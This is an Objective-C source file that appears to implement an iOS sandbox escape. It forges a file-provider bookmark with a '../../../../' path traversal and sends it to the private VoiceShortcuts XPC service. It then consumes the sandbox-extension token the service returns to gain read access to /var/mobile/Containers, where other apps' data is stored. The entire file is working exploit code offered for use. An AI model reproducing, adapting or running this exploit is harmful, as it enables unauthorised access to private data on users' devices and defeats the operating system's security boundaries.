//
//  blob_swap.m
//  blobswap
//
//  Created by ruter on 12.12.26.
//

#include <dlfcn.h>
#include <string.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

#import "blob_swap.h"
#import "bookmark.h"


@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;
static NSData *g_carrier;

void bs_set_carrier(NSData *bm) {
    g_carrier = [bm copy];
}

static bool bs_connect(void) {
    if (g_proxy) {
        return true;
    }
    
    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) {
        return false;
    }
    
    // there has to be a better way to do this omfg
    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop
    
    if (!g_conn) {
        return false;
    }
    
    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        (void)e;
    }];
    
    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v; [d getBytes:&v range:NSMakeRange(off, 4)];
    
    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);
    
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);
            
            if (!ok) break;
            if (key == wanted) return off;
        }
        
        toc = next;
    }
    
    return UINT32_MAX;
}

static NSData *carrier(NSString **blob) {
    NSData *bookmark = g_carrier;

    if (!bookmark.length) {
        return nil;
    }

    
    BOOL ok = true;
    uint32_t header = read32(bookmark, 12, &ok);
    uint32_t offset = key_off(bookmark, header, 0x2070);
    
    if (!ok || offset == UINT32_MAX) {
        return nil;
    }
    
    NSUInteger base = header + offset;
    uint32_t len = read32(bookmark, base, &ok);
    if (!ok || base + 8 + len > bookmark.length) {
        return nil;
    }
    
    NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)bookmark.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
    NSArray *parts = [id_str componentsSeparatedByString:@"/"];
    if (parts.count < 4) {
        return nil;
    }
    
    if (blob) *blob = parts[1];
    
    return bookmark;
}

bool bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;
    if (!bs_connect()) return false;
    if (!target.length) target = @"/var/mobile/Containers";
    target = [target stringByStandardizingPath];

    // This integration exposes only the Containers route; Library and Media are not granted.
    NSString *containers = @"/var/mobile/Containers";
    if (![target isEqualToString:containers] &&
        ![target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        return false;
    }

    NSString *relative = [target isEqualToString:containers]
        ? @"../../../../"
        : [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    NSString *provider = @"com.apple.mobileslideshow.PhotosFileProvider";


    NSString *blob;
    NSData *valid_carrier = carrier(&blob);
    if (!valid_carrier) return false;

    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@//%@", blob, provider, relative];

    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(valid_carrier.bytes, valid_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        return false;
    }

    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);

    __block FPSandboxingURLWrapper *wrapper;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);
    [g_proxy resolveBookmarkData:forged completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        (void)e;
        dispatch_semaphore_signal(sema);
    }];

    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        return false;
    }
    if (!wrapper) {
        return false;
    }

    NSData *scope;
    id wrapper_obj = wrapper;
    @try {
        scope = [wrapper_obj valueForKey:@"scope"];
    } @catch (__unused NSException *x) {
        return false;
    }

    if (scope.length) {
        NSMutableData *token = [scope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];
        (void)sandbox_extension_consume(token.bytes);
    }

    return access(target.fileSystemRepresentation, R_OK) == 0;
}
